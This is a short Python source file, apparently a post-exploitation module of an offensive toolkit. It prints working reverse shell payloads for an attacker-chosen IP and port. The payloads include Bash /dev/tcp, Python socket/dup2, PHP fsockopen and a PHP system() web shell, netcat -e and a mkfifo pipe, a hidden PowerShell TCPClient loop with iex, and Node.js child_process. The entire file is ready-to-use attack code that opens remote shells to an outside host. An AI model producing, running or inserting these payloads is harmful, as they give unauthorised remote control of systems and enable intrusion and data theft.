#!/usr/bin/env python3
# modules/post/shellgen.py - Reverse shell generator

from utils.color import green, cyan, yellow

def run(ip="127.0.0.1", port=4444):
    print(cyan(f"\n[+] Reverse shell generator → {ip}:{port}"))

    print(yellow("\n[*] Bash"))
    print(green(f"  bash -i >& /dev/tcp/{ip}/{port} 0>&1"))
    print(green(f"  bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'"))

    print(yellow("\n[*] Python"))
    print(green(f"""  python -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'"""))
    print(green(f"""  python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("{ip}",{port}));os.dup2(s.fileno(),0); os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'"""))

    print(yellow("\n[*] PHP"))
    print(green(f"""  php -r '$sock=fsockopen("{ip}",{port});exec("/bin/sh -i <&3 >&3 2>&3");'"""))
    print(green(f"""  <?php system("bash -c 'bash -i >& /dev/tcp/{ip}/{port} 0>&1'"); ?>"""))

    print(yellow("\n[*] Netcat"))
    print(green(f"  nc -e /bin/sh {ip} {port}"))
    print(green(f"  rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {ip} {port} >/tmp/f"))

    print(yellow("\n[*] PowerShell"))
    print(green(f"""  powershell -NoP -NonI -W Hidden -Exec Bypass -Command "$c=New-Object Net.Sockets.TCPClient('{ip}',{port});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{;$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$r2=$r+'PS '+(pwd).Path+'> ';$sb=([text.encoding]::ASCII).GetBytes($r2);$s.Write($sb,0,$sb.Length);$s.Flush()}}" """))

    print(yellow("\n[*] Node.js"))
    print(green(f"""  node -e 'require("child_process").exec("bash -i >& /dev/tcp/{ip}/{port} 0>&1")'"""))

if __name__ == "__main__":
    import sys
    ip = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    port = int(sys.argv[2]) if len(sys.argv) > 2 else 4444
    run(ip, port)
